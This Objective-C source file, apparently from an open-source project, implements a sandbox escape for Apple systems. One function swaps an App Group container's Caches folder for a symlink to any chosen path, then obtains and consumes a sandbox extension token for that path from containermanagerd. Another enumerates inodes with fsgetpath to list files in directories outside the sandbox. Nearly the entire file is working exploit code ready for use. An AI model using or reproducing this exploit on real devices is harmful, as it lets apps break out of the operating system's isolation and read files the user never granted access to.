//
// Escape.m — GPL-3.0 — https://github.com/melvinsh/worse_finder (worse_query / forcequitOS)
//

#import "Escape.h"
#import <Foundation/Foundation.h>
#include <dlfcn.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <fcntl.h>
#include <stdarg.h>
#include <sys/mount.h>
#include <sys/stat.h>

ssize_t fsgetpath(char *buf, size_t buflen, fsid_t *fsid, uint64_t objid);

typedef void *vtool_xpc_object_t;
typedef vtool_xpc_object_t (*xpc_string_create_fn)(const char *);

static vtool_xpc_object_t vtool_xpc_string_create(const char *str) {
    static xpc_string_create_fn create_fn;
    static void *xpc_lib;
    if (!create_fn) {
        xpc_lib = dlopen("/usr/lib/system/libxpc.dylib", RTLD_NOW | RTLD_LOCAL);
        if (!xpc_lib) {
            xpc_lib = dlopen("/usr/lib/libxpc.dylib", RTLD_NOW | RTLD_LOCAL);
        }
        void *sym = dlsym(xpc_lib ? xpc_lib : RTLD_DEFAULT, "xpc_string_create");
        create_fn = (xpc_string_create_fn)sym;
    }
    return create_fn ? create_fn(str) : NULL;
}

typedef void *(*cq_create_fn)(void);
typedef void (*cq_set_u64_fn)(void *, uint64_t);
typedef void (*cq_set_ids_fn)(void *, vtool_xpc_object_t);
typedef void *(*cq_result_fn)(void *);
typedef void (*cq_free_fn)(void *);
typedef char *(*cq_token_fn)(void *);
typedef int64_t (*ext_consume_fn)(const char *);
typedef int (*ext_release_fn)(int64_t);

static NSString *gLastError;

NSString *wq_last_error(void) { return gLastError; }

static void set_error(NSString *format, ...) {
    va_list args;
    va_start(args, format);
    gLastError = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
}

#pragma mark - entitlements

NSArray *wq_entitled_groups(void) {
    NSMutableArray *candidates = [NSMutableArray array];
    void *security = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_NOW | RTLD_LOCAL);
    if (security) {
        typedef void *(*task_create_fn)(CFAllocatorRef);
        typedef CFTypeRef (*copy_value_fn)(void *, CFStringRef, CFErrorRef *);
        task_create_fn task_create = (task_create_fn)dlsym(security, "SecTaskCreateFromSelf");
        copy_value_fn copy_value = (copy_value_fn)dlsym(security, "SecTaskCopyValueForEntitlement");
        if (task_create && copy_value) {
            void *task = task_create(kCFAllocatorDefault);
            if (task) {
                CFTypeRef value = copy_value(task, CFSTR("com.apple.security.application-groups"), NULL);
                if (value) {
                    if (CFGetTypeID(value) == CFArrayGetTypeID()) {
                        for (id group in (__bridge NSArray *)value) {
                            if ([group isKindOfClass:[NSString class]]) [candidates addObject:group];
                        }
                    }
                    CFRelease(value);
                }
                CFRelease(task);
            }
        }
    }
    return candidates;
}

NSString *wq_app_group(void) {
    NSFileManager *files = [NSFileManager defaultManager];
    for (NSString *group in wq_entitled_groups()) {
        if ([files containerURLForSecurityApplicationGroupIdentifier:group]) return group;
    }
    return nil;
}

static void restore_caches(NSString *group) {
    NSFileManager *files = [NSFileManager defaultManager];
    NSURL *root = [files containerURLForSecurityApplicationGroupIdentifier:group];
    if (!root) return;
    NSURL *caches = [root URLByAppendingPathComponent:@"Library/Caches"];
    [files removeItemAtURL:caches error:nil];
    [files createDirectoryAtURL:caches withIntermediateDirectories:NO attributes:nil error:nil];
}

int64_t wq_grant(NSString *target, NSString *group, BOOL alt_flags) {
    gLastError = nil;

    if (target.length == 0 || ![target hasPrefix:@"/"]) {
        set_error(@"target is not an absolute path");
        return -254;
    }

    struct stat st;
    if (lstat(target.fileSystemRepresentation, &st) != 0) {
        set_error(@"target does not exist: %s", strerror(errno));
        return -255;
    }

    NSFileManager *files = [NSFileManager defaultManager];
    NSURL *root = [files containerURLForSecurityApplicationGroupIdentifier:group];
    if (!root) {
        set_error(@"no accessible App Group container for %@", group);
        return -1;
    }
    NSString *caches = [[root URLByAppendingPathComponent:@"Library/Caches"] path];

    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) {
        set_error(@"dlopen(libsystem_containermanager) failed: %s", dlerror());
        return -2;
    }

    cq_create_fn create = (cq_create_fn)dlsym(mgr, "container_query_create");
    cq_set_u64_fn set_class = (cq_set_u64_fn)dlsym(mgr, "container_query_set_class");
    cq_set_ids_fn set_groups = (cq_set_ids_fn)dlsym(mgr, "container_query_set_group_identifiers");
    cq_set_u64_fn set_flags = (cq_set_u64_fn)dlsym(mgr, "container_query_operation_set_flags");
    cq_set_u64_fn set_part = (cq_set_u64_fn)dlsym(mgr, "container_query_operation_set_part");
    cq_result_fn single = (cq_result_fn)dlsym(mgr, "container_query_get_single_result");
    cq_free_fn free_query = (cq_free_fn)dlsym(mgr, "container_query_free");
    cq_token_fn copy_token = (cq_token_fn)dlsym(mgr, "container_copy_sandbox_token");
    ext_consume_fn consume = (ext_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");

    if (!create || !set_class || !set_groups || !set_flags || !set_part ||
        !single || !free_query || !copy_token || !consume) {
        set_error(@"could not resolve the container query API");
        dlclose(mgr);
        return -2;
    }

    void *query = create();
    if (!query) {
        set_error(@"container_query_create failed");
        dlclose(mgr);
        return -3;
    }

    set_class(query, 7);
    vtool_xpc_object_t identifier = vtool_xpc_string_create(group.UTF8String);
    if (!identifier) {
        set_error(@"xpc_string_create unavailable");
        free_query(query);
        dlclose(mgr);
        return -2;
    }
    set_groups(query, identifier);
    set_part(query, 3);
    set_flags(query, alt_flags ? 0x0000000800000000ULL : 0x0000008000000000ULL);

    [files removeItemAtPath:caches error:nil];
    if (![files createSymbolicLinkAtPath:caches withDestinationPath:target error:nil]) {
        set_error(@"could not replace %@ with a symlink: %s", caches, strerror(errno));
        free_query(query);
        dlclose(mgr);
        restore_caches(group);
        return -4;
    }

    void *result = single(query);
    if (!result) {
        set_error(@"query rejected by containermanagerd");
        free_query(query);
        dlclose(mgr);
        restore_caches(group);
        return -5;
    }

    char *token = copy_token(result);
    if (!token) {
        set_error(@"kernel refused to issue a sandbox extension");
        free_query(query);
        dlclose(mgr);
        restore_caches(group);
        return -6;
    }

    int64_t handle = consume(token);
    if (handle < 0) set_error(@"sandbox_extension_consume failed (%lld)", (long long)handle);

    free(token);
    free_query(query);
    dlclose(mgr);
    restore_caches(group);
    return handle;
}

void wq_release(int64_t handle) {
    if (handle < 0) return;
    ext_release_fn release = (ext_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (release) release(handle);
}

uint64_t wq_baseline_inode(void) {
    NSURL *url = [NSURL fileURLWithPath:[NSTemporaryDirectory() stringByAppendingPathComponent:
        [NSString stringWithFormat:@"baseline-%@", NSUUID.UUID.UUIDString]]];
    if (![@"helloworld" writeToURL:url atomically:YES encoding:NSUTF8StringEncoding error:nil]) return 0;
    struct stat st;
    uint64_t inode = 0;
    if (stat(url.path.fileSystemRepresentation, &st) == 0) inode = st.st_ino;
    [[NSFileManager defaultManager] removeItemAtURL:url error:nil];
    return inode;
}

NSArray *wq_pathleak(NSString *path, uint64_t max_inode) {
    if (path.length == 0 || max_inode < 1) return nil;

    NSString *dir = path;
    while (dir.length > 1 && [dir hasSuffix:@"/"]) dir = [dir substringToIndex:dir.length - 1];

    struct statfs sfs;
    if (statfs(dir.fileSystemRepresentation, &sfs) != 0) return nil;
    fsid_t fsid = sfs.f_fsid;

    char prefix[PATH_MAX];
    if (![dir getFileSystemRepresentation:prefix maxLength:sizeof(prefix)]) return nil;
    size_t prefix_length = strlen(prefix);
    if (prefix_length == 1 && prefix[0] == '/') prefix_length = 0;

    NSMutableArray *result = [NSMutableArray array];
    char buffer[PATH_MAX];

    for (uint64_t inode = 1; inode <= max_inode; inode++) {
        ssize_t n = fsgetpath(buffer, sizeof(buffer), &fsid, inode);
        if (n <= 0) continue;
        if (strncmp(buffer, prefix, prefix_length) != 0) continue;
        if (buffer[prefix_length] != '/') continue;
        if (strchr(buffer + prefix_length + 1, '/')) continue;

        NSString *string = [[NSFileManager defaultManager] stringWithFileSystemRepresentation:buffer
                                                                                     length:strlen(buffer)];
        if (string) [result addObject:string];
    }
    return result;
}